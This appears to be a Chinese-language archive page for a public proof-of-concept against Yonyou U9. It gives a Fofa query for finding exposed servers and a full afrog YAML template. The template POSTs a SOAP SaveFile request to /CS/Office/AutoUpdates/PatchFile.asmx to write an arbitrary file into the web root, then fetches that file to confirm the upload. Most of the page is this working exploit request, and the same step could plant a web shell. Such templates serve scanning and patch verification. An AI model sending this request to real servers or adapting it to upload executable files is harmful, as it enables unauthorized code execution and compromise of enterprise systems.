---
title: 'yonyou-u9-patchfile-fileupload: 用友U9 PatchFile.asmx接口任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u9-patchfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/XJIT0vMjeXL0GvPgvA0SSBeaDH9VB-EU2RZbC46ceuYwzqtFHt6kTQkvp0fnKlm8Dxnf0HwEXGkFarkbP-DitsfS4Grq95QPwWddgAppNgefxpy0ZLpIRpv0AqJUCAxEqv8EpA
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B-U9-PatchFile.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1/blob/main/%E7%94%A8%E5%8F%8BU9-PatchFile.asmx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2443536.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%B3%BB%E7%BB%9F-U9%E4%BC%81%E4%B8%9A%E7%89%88%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2633969.html
- https://cn-sec.com/archives/2463536.html
- https://www.ddpoc.com/DVB-2024-6019.html
- https://cn-sec.com/archives/2445181.html
---

# yonyou-u9-patchfile-fileupload: 用友U9 PatchFile.asmx接口任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XJIT0vMjeXL0GvPgvA0SSBeaDH9VB-EU2RZbC46ceuYwzqtFHt6kTQkvp0fnKlm8Dxnf0HwEXGkFarkbP-DitsfS4Grq95QPwWddgAppNgefxpy0ZLpIRpv0AqJUCAxEqv8EpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友U9"

## PoC

```yaml
id: yonyou-u9-patchfile-fileupload

info:
  name: 用友U9 PatchFile.asmx接口任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: app="用友U9"
  reference:
    - https://mp.weixin.qq.com/s/_xRsb-48Chf16cEDwO1xpg
  tags: yonyou,u9,fileupload
  created: 2024/02/28

set:
  filename: randomLowercase(6)
  randBody: randomLowercase(32)
  base64Body: base64(randBody)
rules:
  r0:
    request:
      method: POST
      path: /CS/Office/AutoUpdates/PatchFile.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <SaveFile xmlns="http://tempuri.org/">
              <binData>{{base64Body}}</binData>
              <path>./</path>
              <fileName>{{filename}}.txt</fileName>
            </SaveFile>
          </soap:Body>
        </soap:Envelope>
    expression: response.status == 200 && response.body.bcontains(b'<SaveFileResult>')
  r1:
    request:
      method: GET
      path: /CS/Office/AutoUpdates/{{filename}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randBody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-u9-patchfile-fileupload-用友u9-patchfile-asmx接口任意文件上传.yaml`](../../pocs/2025/2025_yonyou-u9-patchfile-fileupload-用友u9-patchfile-asmx接口任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u9-patchfile-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B-U9-PatchFile.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1/blob/main/%E7%94%A8%E5%8F%8BU9-PatchFile.asmx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2443536.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%B3%BB%E7%BB%9F-U9%E4%BC%81%E4%B8%9A%E7%89%88%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2633969.html
- https://cn-sec.com/archives/2463536.html
- https://www.ddpoc.com/DVB-2024-6019.html
- https://cn-sec.com/archives/2445181.html
